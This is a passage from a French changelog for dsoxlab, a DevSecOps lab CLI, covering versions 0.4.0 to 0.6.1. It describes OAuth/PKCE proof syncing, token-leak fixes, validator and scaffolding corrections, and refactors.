  annonçait donc reçue une épreuve dont l'exigence critique avait échoué, alors
  que c'est ce champ que lisent les outils consommant l'export. Le score, lui,
  ne bouge pas : le refus est un verdict, pas une pénalité. La preuve poussée
  au portail, elle, était déjà juste, son `validated` valant « tous les tests
  passés et au moins un joué ».

## [0.6.1] - 2026-10-30

### Corrigé

- **`run` n'annonce plus que `check` n'enregistre rien.** Son panneau d'accueil
  disait « Rien n'est enregistré », alors que `check` enregistre le score et
  l'annonce (`check_result_saved`). Un apprenant qui croyait le panneau se
  trompait sur sa propre progression. Signalé dans #333, relevé en documentant
  la CLI pour la formation.

- **Le lab de démonstration et `hint` disent désormais la même chose.** Son
  énoncé promettait que `hint` annonce son coût *avant* ; le code enregistre le
  coût, puis affiche l'indice. C'est le texte qui est corrigé, et non le
  comportement : ajouter une confirmation changerait la CLI pour tous ses
  appelants, ce qui déborde une issue sur les messages, et demander un indice,
  c'est le payer.

- **Plus aucune chaîne française ne porte de tiret cadratin.** Vingt-six en
  portaient, et la charte du site l'interdit : une sortie de la CLI recopiée
  dans une page faisait échouer son contrôle de relecture. Chacune a été
  traitée selon le rôle du tiret, deux-points quand il introduisait une
  explication, virgule ou point ailleurs, jamais mécaniquement.

- **`hint_label` est traduit.** Le fichier français affichait
  `💡 Hint {index}/{total}`.

### Retiré

- **`next_no_context`, une chaîne morte.** Elle n'était appelée nulle part, et
  c'est délibéré : le garde-fou de contexte de `next` a été retiré à dessein,
  puisque sans contexte il propose le premier lab non fait. La chaîne n'avait
  plus d'emploi à retrouver.

## [0.6.0] - 2026-10-28

### Ajouté

- **`dsoxlab login`, `dsoxlab push`, `dsoxlab logout` : remettre ses preuves
  sans navigateur.** Jusqu'ici une preuve arrivait au portail à la main :
  `dsoxlab export` écrivait un fichier, que l'apprenant importait dans son
  navigateur. Mesuré sur le portail que cette version vise, cela donnait
  **12 preuves synchronisées pour 242 apprenants**, alors que 232 avaient ouvert
  une formation et 141 passé un quiz. Ce 12 ne mesurait pas la pratique : il
  mesurait qui avait fait une manipulation de plus.

  La voie nouvelle est **opt-in de bout en bout**, et rien ne part sans que
  trois choses coïncident : le catalogue déclare un bloc `learning.sync`,
  l'apprenant a joué `dsoxlab login`, et il tape `dsoxlab push`. Aucun `check`,
  aucun `submit`, aucune commande de parcours n'envoie quoi que ce soit.

- **`learning.sync` dans `meta.yml`** : l'API de synchronisation qu'un catalogue
  déclare, avec `protocol`, `api`, `issuer`, `oauth_domain`, `client_id` et
  `callback_url` **ou** `callback_port`. Quatre adresses publiques et un
  identifiant de client OAuth
  **public**, que PKCE permet d'employer sans secret : c'est pour cela que ce
  bloc peut vivre dans un dépôt versionné sans rien y exposer. Un catalogue qui
  ne déclare rien fonctionne exactement comme avant.

- **Authorization Code + PKCE S256**, avec un repli pour une machine sans
  navigateur (`login --no-browser`) : l'URL s'affiche, l'apprenant l'ouvre
  ailleurs, et recopie l'URL de retour. Le vérificateur PKCE ne quitte jamais la
  machine et aucun jeton ne passe par l'historique du shell, raison pour
  laquelle aucune option `--jeton` n'existe.

- **Deux formes d'adresse de retour, parce qu'une seule ne suffit pas.**
  `callback_port` écoute une boucle locale et rend la main tout seul.
  `callback_url` nomme une page du portail qui affiche le code à recopier :
  plus lent, et **parfois le seul chemin**. Mesuré le 2026-10-28 sur un pool
  Cognito réel, dont la page de connexion gérée est en version 2 : même client,
  retour en `https` 302, retour en `http://127.0.0.1:14123/` **403**.
  Enregistrer l'adresse ne suffit donc pas, et l'API Cognito, elle, l'accepte
  sans broncher. Les deux formes sont exclusives, et un catalogue qui déclare
  les deux, ou aucune, se le voit dire.

- **Une session est liée au portail entier, pas à son seul émetteur.**
  Le fichier de session porte désormais l'`api`, le domaine OAuth et le client
  pour lesquels il a été obtenu, et `push` refuse d'employer une session dont
  ces trois champs ne correspondent pas au catalogue courant. Sans cela, un
  catalogue installé par `catalog add`, donc cloné depuis une adresse
  quelconque, n'avait qu'à déclarer l'`issuer` du vrai portail et sa propre
  `api` : au premier `push`, et **avant toute écriture**, le jeton d'accès
  partait vers l'hôte de son choix, puis le jeton de rafraîchissement vers son
  `oauth_domain`. Mesuré sur cette branche avant correction. Une session écrite
  par une version antérieure n'a pas ces champs et appelle une reconnexion.

- **Aucune redirection n'est suivie, et aucune réponse n'est lue sans borne.**
  `urllib` suit les redirections en conservant l'en-tête `Authorization`, et
  accepte une cible en `http` : un portail répondant `302` sur un `GET` faisait
  partir le jeton en clair, en contournant la politique d'URL qui n'avait
  contrôlé que l'adresse de départ. Les réponses sont désormais lues jusqu'à
  8 Mo, pas au-delà.

- **Le code d'autorisation ne va plus au journal.** Le serveur de retour local
  journalisait sa ligne de requête, `code=` compris, dans le fichier que
  `dsoxlab support` ramasse et qu'un `support --issue` publie. Seul le statut
  y est écrit.

- **Une fusion, jamais un écrasement.** Le compte peut porter des tentatives
  jouées sur une autre machine. `push` relit, fusionne par la clé de
  dédoublonnage du portail lui-même (catalogue, lab, date de tentative) et écrit
  sous condition ; sur un conflit de révision, il relit et refusionne, jusqu'à
  trois fois.

### Modifié

- **`LearningDefinition` n'affirme plus que dsoxlab n'envoie jamais rien.** Sa
  docstring et la description de `meta.schema.json` le disaient, et c'était vrai
  du seul `portal_url`, qui reste un lien que l'apprenant lit et décide
  d'ouvrir. Ce qui n'a pas changé, et qui comptait : aucun jeton, aucune clé
  d'API, aucun en-tête d'autorisation, aucun webhook, aucune commande dans un
  catalogue.

### Corrigé

- **Une preuve que le portail écarterait n'est plus émise.** Le portail relit son
  magasin en **tout ou rien** : une seule ligne écartée lui fait rendre un
  magasin *vide*, donc tout l'historique affiché de l'apprenant disparaîtrait,
  sans message. Deux cas ordinaires produisaient une telle ligne : un lab qui
  n'est plus dans le catalogue (renommé, déplacé, supprimé), dont le `lab_type`
  vaut alors `null`, et un lab de type `validation`. Ils sont désormais filtrés
  avant l'envoi, **comptés**, et nommés : une tentative qui ne paraîtra jamais
  sur le compte se dit, elle ne se déduit pas d'un total qui ne tombe pas juste.

## [0.5.5] - 2026-10-19

### Corrigé

- **`dsoxlab new lab` annonçait une section et écrivait dans une autre.**
  `_inscrire_dans_une_section` lisait le nom de la PREMIÈRE section, puis
  cherchait `labs: []` dans TOUT le reste du fichier. Sur un catalogue à
  plusieurs sections dont une vide, le lab partait dans cette section vide
  pendant que le message nommait la première.

  Ce n'est pas un défaut de rangement, c'est un message qui mentait, et la
  position dont il parlait EST l'ordre pédagogique : `discovery/scanner.py` en
  dérive `bloc_order`, et `next` s'en sert. Mesuré le même jour sur
  bdd-dsoxlab-training : deux labs sont partis dans une autre section que celle
  annoncée, et ce sont exactement les deux créés tant qu'une section vide
  subsistait.

  La recherche est désormais bornée à la première section. Le défaut demande
  DEUX sections dont une vide pour se montrer, et un `meta.yml` d'une seule
  section ne le montre jamais : c'est ce qui lui a permis de survivre.

  Trois tests de `tests/test_scaffold.py` tiennent l'invariant : la section
  annoncée est toujours celle qui a reçu le lab. Deux d'entre eux rougissent
  quand on retire la borne.

- **Tout provisionnement Debian 13 ou Ubuntu 26 sortait avec un cloud-init en
  `status: error`, et aucun `dig` sur les VM.** Les gabarits cloud-init
  packagés pour Debian et Ubuntu citaient `dnsutils`, qui n'était qu'un paquet
  de transition : il a été retiré de Debian 13 et d'Ubuntu 26, où il n'a donc
  plus de candidat. cloud-init échoue alors sur tout son module de paquets,
  signale l'erreur, et le provisionnement continue en annonçant ses hôtes
  prêts.

  Mesuré sur une VM Debian 13.7 fraîchement provisionnée : `apt-cache policy
  dnsutils` répond `Candidate: (none)`, là où `bind9-dnsutils` répond
  `1:9.20.29-1~deb13u1`. Les autres paquets de la liste étaient bien installés,
  donc le dégât est borné à l'absence de `dig` et `nslookup`, plus un message
  d'erreur à chaque provisionnement. Un message qu'on apprend à ignorer ne
  protège plus personne, et le prochain paquet retiré se cacherait derrière le
  même bruit.

  `bind9-dnsutils` existe depuis Debian 11 et Ubuntu 21.04 : il couvre donc
  aussi les distributions plus anciennes du contrat (`debian12`, `ubuntu22`).

  `tests/test_cloud_init_templates.py` refuse désormais un paquet de transition
  connu pour avoir disparu dans n'importe quel cloud-init packagé, et exige un
  outil de résolution DNS dans ceux de Debian et d'Ubuntu. C'est un lint, pas
  une mesure : rien ici n'interroge un miroir, donc il dit seulement qu'aucun
  paquet connu pour avoir disparu ne figure dans la liste. Elle s'allonge d'un
  nom chaque fois qu'un provisionnement en désigne un, ce qui est la façon dont
  celui-ci a été trouvé.

## [0.5.4] - 2026-10-19

### Corrigé

- **Un fichier de solution dont l'extension n'était pas dans une liste de six
  n'était même pas ouvert.** `validate_solutions_encrypted` tenait une liste
  blanche (`.yaml`, `.yml`, `.sh`, `.py`, `.bash`, `.txt`) : un
  `solution/Dockerfile`, un `main.tf`, un `Makefile` ou un `reponses.json`
  passaient en silence, et le contrôle concluait au vert sans les avoir
  regardés. C'est la faute que la docstring de cette même fonction consigne
  déjà un cran plus haut, où elle ne regardait qu'une des deux dispositions de
  solutions et rendait du vert sur quatre catalogues qui portaient 71 fichiers
  en clair.

  Le filtre est désormais une liste d'exclusion : tout fichier texte est
  contrôlé, sauf ce qui est écrit pour être lu (`.md` et compagnie) et les
  binaires, qui ne révèlent aucune réponse en s'ouvrant et que le chiffrement
  n'améliorerait pas. Une liste blanche de langages est toujours en retard sur
  ce que les labs emploient.

  Mesuré sur les 22 catalogues avant d'être imposé : un seul cas réel
  apparaît, un `solution/Dockerfile` dans un catalogue qui ne déclare pas ses
  solutions en clair. Les trois catalogues qui le déclarent restent exemptés,
  donc aucune fausse alerte.

### Ajouté

- **Un seuil de réussite sur un lab qui n'évalue pas est désormais refusé.**
  Quatre labs d'un catalogue servaient d'épreuve de fin de niveau en étant
  déclarés `lab_type: lab`, et l'écart ne s'est vu qu'en aval, dans le site qui
  met ces niveaux en forme. Ce cas précis ne peut pas être attrapé en amont :
  rien dans un `lab.yaml` ne dit qu'un lab clôt un niveau, donc le contrôle qui
  l'a trouvé est à sa place là où vit la déclaration. L'audit a en revanche mis
  au jour une contradiction que le catalogue porte seul et que rien ne
  contrôlait : `exam_passing_score` sur une forme qui n'évalue pas. Le moteur
  rend le verdict que `submit` affiche, pendant que tout ce qui range les labs
  par forme classe celui-ci parmi les exercices, et les deux lectures du même
  fichier divergent sans qu'aucune échoue. Mesuré sur les 424 labs des 22
  catalogues avant d'être imposé : les 21 labs qui déclarent un seuil sont tous
  un `challenge` ou un `capstone`, donc l'invariant était déjà tenu et aucun
  catalogue ne doit rien. Le message nomme la sortie, pas seulement la faute,
  pour que le contrôle ne se contourne pas en retirant le champ.

## [0.5.3] - 2026-10-17

### Corrigé

- **Le `.gitignore` d'un catalogue neuf ne couvrait aucun artefact Python.**
  Mesuré sur sept catalogues fraîchement créés : `__pycache__/`,
  `.pytest_cache/` et `.venv/` y apparaissaient en non-suivi dès la première
  suite de tests, parce que le gabarit ne couvrait que la progression, la clé
  privée et les répertoires de travail. Un `git status` encombré est ce qui
  fait manquer les vrais changements. Six motifs ajoutés.

- **Les hooks d'espaces réécrivaient `LICENSE`.** `end-of-file-fixer` lui
  retirait sa ligne finale à chaque passage : sur ces mêmes sept catalogues,
  `git status` affichait `M LICENSE` sans qu'aucun humain y ait touché. Le
  texte d'une licence se reconnaît au caractère près, et c'est ainsi que GitHub
  l'identifie : les deux hooks l'excluent désormais. Le même défaut avait été
  corrigé dans ce dépôt plus tôt le même jour, pour les licences packagées.

- **Un catalogue neuf ne contrôlait pas son verrou.** Les treize dépôts
  établis portent tous le hook `uv lock --check` ; le socle n'en produisait
  aucun. Un verrou qui dérive de son `pyproject.toml` ne verrouille plus rien,
  et c'est lui que les scanners de vulnérabilités lisent.

  Le socle ne peut pas produire un verrou, puisque le résoudre demande le
  réseau. Le hook est donc posé AVEC sa consigne, et `new catalog` nomme
  désormais `uv lock` comme premier geste, dans les deux langues.

### Ajouté

- **Trois cliquets.** `tests/test_socle_du_catalogue.py` vérifie que le
  `.gitignore` couvre les artefacts des outils, qu'aucun hook d'espaces ne
  touche `LICENSE`, et que le verrou est contrôlé au commit avec sa consigne
  énoncée. Prouvé par trois mutations, toutes attrapées, et par le
  comportement : un catalogue créé avec cette branche affiche **zéro** fichier
  non suivi après une suite de tests et **zéro** fichier modifié après les
  hooks d'espaces.

## [0.5.2] - 2026-10-17

### Corrigé

- **Le socle ne lance plus le moteur sans borne de version.** Sept catalogues
  fraîchement créés l'ont révélé le 2026-10-17 : leur CI portait
  `uv tool install dsoxlab` et leur pre-commit
  `entry: dsoxlab validate-structure`. Le second est le pire, car il emploie le
  `dsoxlab` du `PATH`, c'est-à-dire ce qui traîne sur la machine du
  contributeur. Les douze catalogues établis venaient d'être alignés sur une
  borne commune le même jour : tout catalogue neuf naissait donc avec la dette
  qu'on venait de solder, et sous une forme que la correction ne couvrait même
  pas.

  Les deux déclarent désormais `dsoxlab>=<version qui a écrit le catalogue>`.
  C'est la seule borne affirmable sans analyser le contenu : un socle produit
  par la 0.5.2 suppose au moins la 0.5.2. Une valeur figée dans le gabarit se
  périmerait au premier contrat qui gagne un champ, ce qui est exactement le
  défaut corrigé.

  Les `uv tool install dsoxlab` des README et des CONTRIBUTING restent nus à
  dessein : ils s'adressent à un apprenant, qui doit prendre la dernière
  version. Ce sont des instructions, pas des appels.

- **`scripts/gen-catalogues.py --mesurer` nomme ce qu'il écarte.** Il répondait
  « manifeste en accord avec le disque (12 catalogues) » quand le disque en
  portait **dix-neuf** : une seule ligne, `if labs:`, sautait en silence tout
  catalogue sans lab. Le filtre se défend, puisque `dsoxlab catalog list` n'a
  rien à proposer d'un catalogue vide ; le message ne se défendait pas,
  puisqu'il annonçait un accord en ayant écarté un tiers du disque.

  C'est le défaut même que ce script existait pour empêcher : la liste des
  catalogues avait déjà été écrite une fois avec six entrées quand le disque en
  portait douze, et 901 messages avaient été sautés sans qu'aucun contrôle le
  dise. Partir du disque ne suffit pas, il faut dire ce qu'on en écarte.

  Un second défaut se cachait derrière le premier : un catalogue inscrit au
  manifeste qui tombait à zéro lab était signalé « introuvable sur le disque :
  vérifie qu'il n'a pas été renommé », envoyant chercher un renommage qui
  n'avait pas eu lieu.

### Ajouté

- **Un cliquet pour chacun.** `tests/test_socle_du_catalogue.py` refuse tout
  appel non borné dans ce que le socle EXÉCUTE, et vérifie que la borne vaut la
  version du moteur et non une valeur figée. Les commentaires qui citent
  `uvx dsoxlab` pour expliquer pourquoi on ne l'emploie pas sont exemptés, sans
  quoi la justification serait impossible à écrire. Prouvé par trois mutations,
  toutes attrapées, dont deux sont les défauts exactement observés sur les sept
  nouveaux catalogues.

## [0.5.1] - 2026-10-17

### Ajouté

- **`new catalog` produit la chaîne de publication, et non la seule CI.** Un
  catalogue qu'il créait portait **un** workflow, `ci.yml`. Pas de
  `release.yml`, pas de `attester.yml`, pas de `RELEASING.md` : il n'avait
  aucun moyen de publier. Mesuré le 2026-10-17, quatre catalogues ont dû
  recevoir ces fichiers à la main, copiés depuis un dépôt frère, et **la copie
  a échoué** : le `release.yml` du dépôt source empaquetait `meta.fr.yml` et
  `curriculums.yml`, absents de la cible, si bien que `tar` sortait en 2 sous
  `set -euo pipefail` et que le premier tag d'un catalogue n'a rien publié. Le
  message « Cannot stat » se perdait au milieu d'un job de build.

  Le socle produit désormais `.github/workflows/release.yml`,
  `.github/workflows/attester.yml`, `RELEASING.md` et `RELEASING.fr.md`. Le
  bundle distingue les chemins **requis** des chemins **facultatifs** : un
  requis absent reste une erreur, et le message le nomme au lieu de laisser
  `tar` parler depuis le milieu de sa liste ; un facultatif absent n'est rien.
  `curriculums.yml` est un programme de certification, `mise.toml` et
  `validation-labs.json` de l'outillage, `scripts` et `uv.lock` n'existent pas
  encore dans un catalogue qui vient d'être créé.

### Corrigé

- **Le cliquet qui empêche la dette de revenir.**
  `tests/test_socle_du_catalogue.py` lit désormais le tableau `REQUIS` du
  `release.yml` produit et vérifie que **chacun** de ses chemins existe dans un
  catalogue neuf. Il vérifie aussi que le workflow se déclenche sur un tag,
  qu'il appelle `attester.yml` au lieu d'attester depuis le job de build, ce
  qu'exige SLSA Build Level 3, et qu'aucun chemin n'est à la fois requis et
  facultatif. Prouvé par trois mutations, toutes attrapées.

  Sans lui, la dette revient au premier chemin ajouté au bundle sans être
  ajouté au socle.

## [0.5.0] - 2026-10-17

### Ajouté

- **`new catalog` produit un catalogue entier, plus une graine.** Il écrivait
  **deux** fichiers, `meta.yml` et `.gitignore`. Tout le reste — README,
  gouvernance, outillage, intégration continue — était donc bâti à la main
  douze fois, et douze fois différemment. Mesuré à la racine des douze
  catalogues avant d'écrire ceci :

  ```
  invariant (12/12) : .gitignore, LICENSE, README.md, README.fr.md,
                      conftest.py, labs/, meta.yml, pyproject.toml, scripts/
  dérive (10-11/12) : .github/, .pre-commit-config.yaml, tests/, CHANGELOG,
                      CODE_OF_CONDUCT, CONTRIBUTING, SECURITY
  les deux derniers : 14 et 19 entrées, contre 28 à 43 pour les dix autres
  ```

  Et sur les README : 1 931 octets sans un seul titre de niveau 2 d'un côté,
  33 000 de l'autre. Un générateur qui ne produit que la graine laisse cette
  dérive se recréer à chaque catalogue.

  Il écrit désormais **vingt** fichiers, et le résultat passe
  `validate-structure` et ses propres garde-fous **sans une retouche**. Le
  README porte les quatorze sections de la structure de référence dans les deux
  langues, et sept de ces quatorze décrivent dsoxlab et non le domaine : elles
  sont donc identiques dans tous les catalogues. Les sept autres portent un
  « À remplir » explicite.

- **`new lab` produit un lab bilingue, et l'inscrit dans une section.** Trois
  défauts, tous attrapés par les garde-fous que `new catalog` produit
  désormais, ce qui est exactement leur raison d'être : le lab n'était inscrit
  dans **aucune** section du `meta.yml`, donc `next` ne savait pas où le placer
  dans la progression ; il n'avait **aucune version française**, donc un lab
  créé par l'outil était immédiatement non conforme à la règle bilingue du
  projet ; et ses gabarits `README.md` et `scenario.md` étaient écrits **en
  français**, alors que la convention réserve le fichier sans suffixe à
  l'anglais.

- **`repo.solutions`** dans `meta.yml`, `encrypted` (le défaut) ou
  `plaintext`. Voir plus bas.

### Corrigé

- **Le contrôle des solutions regardait une disposition sur deux.**
  `validators/content.py` ne lisait que `solution/<chemin du lab>` à la
  **racine** du dépôt. Quatre catalogues rangent leurs corrigés **dans** le
  lab, `labs/<lab>/solution/`, et le contrôle y passait donc au vert **sans
  avoir regardé** : 58 fichiers en clair dans l'un, 11 dans un autre, 1 dans
  deux de plus. Un contrôle qui n'a pas pu regarder ne conclut jamais au vert.

  Il lit maintenant les deux dispositions. Et parce que chez deux de ces
  catalogues le clair est **délibéré** — leurs labs sont enchaînés, et le point
  de départ de chacun *est* la solution du précédent, donc le fichier doit
  pouvoir être copié comme fixture — le contrat gagne
  `repo.solutions: plaintext` pour le dire. Une valeur inconnue retombe sur
  `encrypted` : un contrôle ne se relâche pas sur une faute de frappe.

- **`templates/catalogues.yml` annonçait six catalogues sur douze.** Ce
  manifeste est ce que `dsoxlab catalog list` montre à un apprenant, et son
  propre en-tête consignait déjà la même panne pour le 2026-10-10 (trois
  annoncés, six existants). Elle s'est reproduite, parce qu'une liste tenue à
  la main se périme et que rien ne la mesurait. Les six manquants sont ajoutés,
  chacun confronté à l'API GitHub d'abord, et deux contrôles tiennent
  désormais la liste : l'un compare le README au manifeste et tourne en CI,
  l'autre compare le manifeste au **disque** et ne peut tourner que là où les
  catalogues sont clonés. Sans eux, il s'abstient au lieu de conclure.

## [0.4.1] - 2026-10-17

### Corrigé

- **Une suite entièrement skippée annonçait le succès, notait 0, et inscrivait
  ce 0.** Trouvé le lendemain de la 0.4.0, par la session qui réatteste les labs
  du site, sur un `check` dont les cinq tests avaient tous skippé :

  ```json
  "ok": true, "passed": 0, "total": 5, "score": 0, "recorded": true
  ```

  suivi de « Tous les tests sont passés. » Le moteur concluait trois fois, et
  dans deux directions opposées : il annonçait le succès, parce que `ok`
  reprenait le code de retour de pytest, qui sort en 0 quand tout skippe ; il
  notait 0 ; et il écrivait ce 0 dans l'historique de l'apprenant. Un lecteur
  automatisé devait choisir entre `ok: true` et `score: 0`, qui se
  contredisent, et un apprenant lisait « tous les tests sont passés » sous un
  « 0 / 100 ».

  Le code de sortie dit la même chose dans les deux modes. La première passe
  n'avait fermé que le chemin humain, parce que le chemin machine retourne
  avant lui et que sa condition de sortie était `not result.ok` : vraie d'un
  échec, fausse d'une suite entièrement skippée. La même exécution sortait donc
  en 0 sous `--json` et en 1 sans, ce qui est précisément la double conclusion
  que cette correction ferme. `ok` ne peut servir de verdict nulle part,
  `--json` compris.

  La notion existait pourtant, `a_mesure()`, et un seul endroit décidait. C'est
  son implémentation qui était fausse : `total > 0` est vrai pour cinq tests
  skippés, puisque le total les compte. **Mesurer, c'est exécuter.** Une suite
  entièrement skippée n'est donc plus ni une réussite ni un échec : rien n'est
  enregistré, le message le dit et nomme la cause habituelle (le lab n'a jamais
  été démarré), et `check` sort en code non nul au lieu d'emprunter la phrase
  du succès.

  La sortie machine gagne `skipped` et `status` (`passed`, `failed`,
  `not_measured`). `ok` ne change pas, parce que c'est un contrat public : il
  dit toujours « aucun test n'a échoué », ce qui reste vrai d'une suite
  skippée. C'est `status` qui tranche, et `recorded` qui dit si la note vaut
  quelque chose. Un harnais qui s'arrêtait à `ok` notait 0 des labs que
  personne n'avait joués.

## [0.4.0] - 2026-10-16

### Ajouté

- **`instructor audit` mesure désormais si un message bilingue peut
  S'EXÉCUTER.** Un catalogue affichait 93 messages bilingues sur 93, et les 93
  rendaient un `NameError` : le nom `message` était parti dans un commentaire
  `noqa` au lieu de l'import, parce qu'un correcteur découpait cette ligne sur
  ses virgules. Trois autres catalogues portaient une variable locale du même
  nom, qui masque le helper pour toute la fonction. Dans les deux cas la forme
  est juste, le fichier s'importe, pytest le collecte, et l'apprenant est le
  premier à le découvrir, sous la forme d'une trace Python au lieu du message.
  Le compte sort en `assertions.unreachable_helper` en `--json`, et en
  avertissement sur la console, jamais dans la ligne de progression : un
  message bilingue qui lève n'est pas un message traduit. `ruff F823` n'attrape
  que l'appel placé AVANT l'affectation ; quatre assertions d'un lab kubernetes
  appelaient le helper après, ce que ruff accepte et que Python refuse.
- **Trois garde-fous de qualité, en cliquets plutôt qu'en seuils.**
  `scripts/complexite.py` mesure ce que `ruff C901` ne voit pas : complexité
  cognitive, profondeur d'imbrication et longueur. Mesuré sur
  `cli/_barres.py`, `_run_ansible_with_progress` affiche une cyclomatique de
  **1** pour 91 lignes et trois fermetures emboîtées, et une cognitive de 54.
  `scripts/code-mort.py` nomme les symboles sans appelant en connaissant les
  décorateurs Typer et les fixtures pytest, ce qui lui permet de faire échouer
  un commit là où vulture (108 lignes, dont environ 80 de faux positifs
  structurels) ne pouvait pas. Les deux comparent à un relevé figé dans
  `scripts/*-reference.json`, qui ne peut que descendre, et tournent en hook
  pre-commit.
- **`scripts/complexite-ecran.py` : la complexité de ce que l'apprenant voit.**
  Joue de vraies commandes à 80, 100, 120 et 160 colonnes et mesure hauteur,
  troncatures, colonnes de tableau, gestes proposés, jargon, sortie d'outil
  brute, largeur minimale lisible et impasses. Tourne au push.

### Modifié

- **Deux dernières fonctions ramenées sous le seuil.** `_apply_translation`
  (28 de cognitive, 49 lignes) devient **3** et 19 lignes : lire la
  traduction, surcharger le dépôt, surcharger les sections. `build_progress`
  (28, 49 lignes) devient **2** et 13 lignes, le résumé d'un bloc et le calcul
  de sa moyenne ayant chacun leur fonction. Hors `run_playbook`, dont l'audit
  a établi que la complexité est nécessaire, le dépôt n'a plus que de la
  complexité assumée : **20 blocs** au-dessus d'un seuil, contre 33 au début
  de ce lot.
- **Les cellules vides des tableaux portaient un tiret cadratin**, que la
  règle de rendu proscrit et que personne ne tape. Elles affichent un point
  médian.

- **Le parseur du contrat se lit par morceaux.** `LabDefinition.from_yaml`
  faisait 156 lignes pour 31 de complexité cognitive et cinq niveaux
  d'imbrication : chargement, fusion de la traduction, cibles, services,
  runtime et recopie des champs, d'un seul tenant. Cinq fonctions nommées plus
  tard, la méthode tombe à **1** et **66 lignes**. Les 374 `lab.yaml` des six
  catalogues ont été relus après coup, en anglais et en français : aucun ne
  disparaît, l'écart est nul partout.
  Le contrôle qui confronte le schéma JSON au parseur a dû être élargi aux
  fonctions du module : limité à la méthode, il serait resté vert en ne
  mesurant plus rien, ce qui est pire que de l'avoir supprimé. Au passage, il
  couvre maintenant la lecture de `meta.<lang>.yml`.

- **Le diagnostic range sans décider en vrac.** `collect_checks` enchaînait
  six familles de contrôles dans une seule fonction de 139 lignes et 43 de
  complexité cognitive, en recalculant au passage les quatre faits dont dépend
  tout le classement requis/informatif. Ces faits sont désormais un objet, et
  chaque famille une fonction : la fonction tombe à **5** et **41 lignes**. Le
  rendu a été comparé caractère par caractère sur `ansible-training`, et le
  contre-exemple d'agnosticisme rejoué : `terraform-training`, sans bloc
  `infra:`, range toujours hyperviseurs et accès sortant en informatifs.
- **La traduction d'un `course.yaml` est sortie du chargeur.**
  `CourseManifest.load` fusionnait les surcharges à cinq niveaux
  d'imbrication, pour 31 de cognitive en 39 lignes : **4** et **19 lignes**
  maintenant. Sept tests couvrent ce chemin, qu'aucun catalogue n'exerce
  aujourd'hui, dont l'invariant qui compte : les sections s'apparient par
  `id`, jamais par position, faute de quoi une traduction partielle pose son
  titre sur la mauvaise section au premier ajout.

- **Deux écrans repris pour ce qu'ils donnent à voir.** Le verdict de `check`
  mettait le score en troisième position, affichait une barre verte à côté d'un
  score rouge, et consacrait une ligne sur trois à « Hints : aucun ». Il tient
  maintenant en trois lignes, score en tête, une seule couleur par état, et la
  ligne des indices n'apparaît que s'il y en a. L'accueil de `run`, premier
  écran d'un apprenant, listait ses commandes en phrases : elles se repliaient
  au milieu et la suite repartait en marge comme une autre entrée. C'est une
  grille à deux colonnes, 13 lignes au lieu de 18, et son cadre passe du jaune
  au cyan, le jaune étant la couleur des avertissements partout ailleurs.
  Au passage, les parenthèses de pluriel disparaissent (« 1 indice utilisé »,
  « 2 indices utilisés ») et les tirets cadratins aussi.

- **`use` ne relit plus le `meta.yml` lui-même.** La commande lisait le
  fichier à la main, en déduisait providers et sections, appliquait trois
  règles de refus puis écrivait le contexte : 103 lignes et 44 de complexité
  cognitive, dont aucune ligne n'était joignable sans passer par la CLI. La
  lecture et les refus vivent dans `services/contexte_service.py` ; la
  commande tombe à **14** et **59 lignes**, et le chemin « rien à poser, donc
  on efface », écrit deux fois à l'identique, ne l'est plus qu'une.
  Dix-sept tests décrivent les trois pièges et surtout leurs contre-cas : une
  section peut porter le nom d'un provider, `linux/l2` valide la section et
  non le niveau, et un dépôt sans bloc `sections` ne filtre rien.

- **`start` annonce les étapes, il ne les contient plus.** La commande était
  une chaîne de `elif` sur l'identifiant d'étape, chacune faisant un vrai
  travail : 85 lignes, 54 de complexité cognitive, sept niveaux d'imbrication.
  Chaque étape est désormais une fonction, l'aiguillage une table, et l'annonce
  de l'étape qui a cassé est hissée en un seul endroit, au lieu d'être réécrite
  dans trois branches sur quatre : une étape ajoutée l'aurait oubliée. La
  commande tombe à **7** de cognitive et **45 lignes**.

- **`doctor` ne décide plus de ce qu'il répare.** La commande portait 121
  lignes et 56 de complexité cognitive : elle partageait les correctifs entre
  ceux qu'on nomme et ceux qu'on joue, vérifiait les préconditions de `sudo`,
  menait la cascade, classait chaque sortie, puis rejugeait le tout pour
  `--strict`, qu'elle appelait depuis cinq endroits. Tout cela vit dans
  `services/remediation.py`, où l'exécuteur est injectable ; la commande tombe
  à **10** de cognitive et **50 lignes**, avec une seule sortie. Quinze tests
  nouveaux décrivent ce qu'aucun n'atteignait : un terminal absent et un `sudo`
  introuvable refusent la cascade **avant** le premier correctif, un échec au
  milieu ne l'arrête pas, et un correctif raté n'annonce plus « effectif après
  redémarrage ».

- **`infra status` mesure sans afficher.** La commande portait 205 lignes et
  une complexité cognitive de 61 : elle construisait l'inventaire, sondait
  chaque hôte, interrogeait l'hyperviseur à travers trois variables `nonlocal`,
  diagnostiquait, puis rendait deux sorties. La mesure vit désormais dans
  `services/infra_state_service.py`, où la sonde réseau est injectable, et la
  phrase de diagnostic dans `reporting` : la commande tombe à **16** de
  cognitive et **79 lignes**. L'interrogation paresseuse de l'hyperviseur est
  conservée, et son état (interrogeable, erreur) reste lisible par l'appelant,
  pour qu'il distingue « aucun domaine » de « rien n'a répondu ».
  Dix tests nouveaux caractérisent le document `--json`, qui n'avait de
  couverture que sur sa partie la plus riche : `provider`, `summary`, la liste
  des champs par hôte et les codes de retour n'étaient tenus par rien. Le rendu
  terminal a été comparé flux par flux à celui de la 0.3.5 sur une
  infrastructure simulée, deux hôtes muets dont un domaine éteint et un domaine
  absent : identique, code de retour compris.

- **`validate-structure` n'est plus la fonction la plus complexe du dépôt.**
  Elle faisait 280 lignes pour une complexité cyclomatique de 53 et une
  cognitive de 65 : onze familles de contrôles enchaînées, le document machine
  tenu au fil de l'eau, le verdict décidé en chemin, et le même patron de trois
  instructions **répété sept fois**. Les contrôles vivent désormais dans
  `services/validation_service.py`, derrière une table que l'on parcourt ; la
  commande tombe à **4** de cognitive et **39 lignes**, et une CI de catalogue
  peut appeler la validation en Python au lieu d'analyser la sortie d'un
  sous-processus. Les deux sorties lisent maintenant le **même** rapport : rien
  ne peut plus signaler au terminal une anomalie que le document taise.
  Le document `--json` est inchangé, vérifié octet pour octet sur les cinq
  catalogues et sur un catalogue fabriqué pour déclencher six familles
  d'anomalies. Cette comparaison n'a pourtant pas vu deux régressions
  d'affichage, trouvées à l'œil : la rubrique du `meta.yml` répétait les
  anomalies de contrat, et les anomalies de structure avaient disparu de
  l'écran alors qu'elles restaient dans le document. Une anomalie porte donc sa
  rubrique en plus de sa famille, et 17 tests tiennent l'ensemble.

- **Les barres de progression ne portent plus la lecture des événements.**
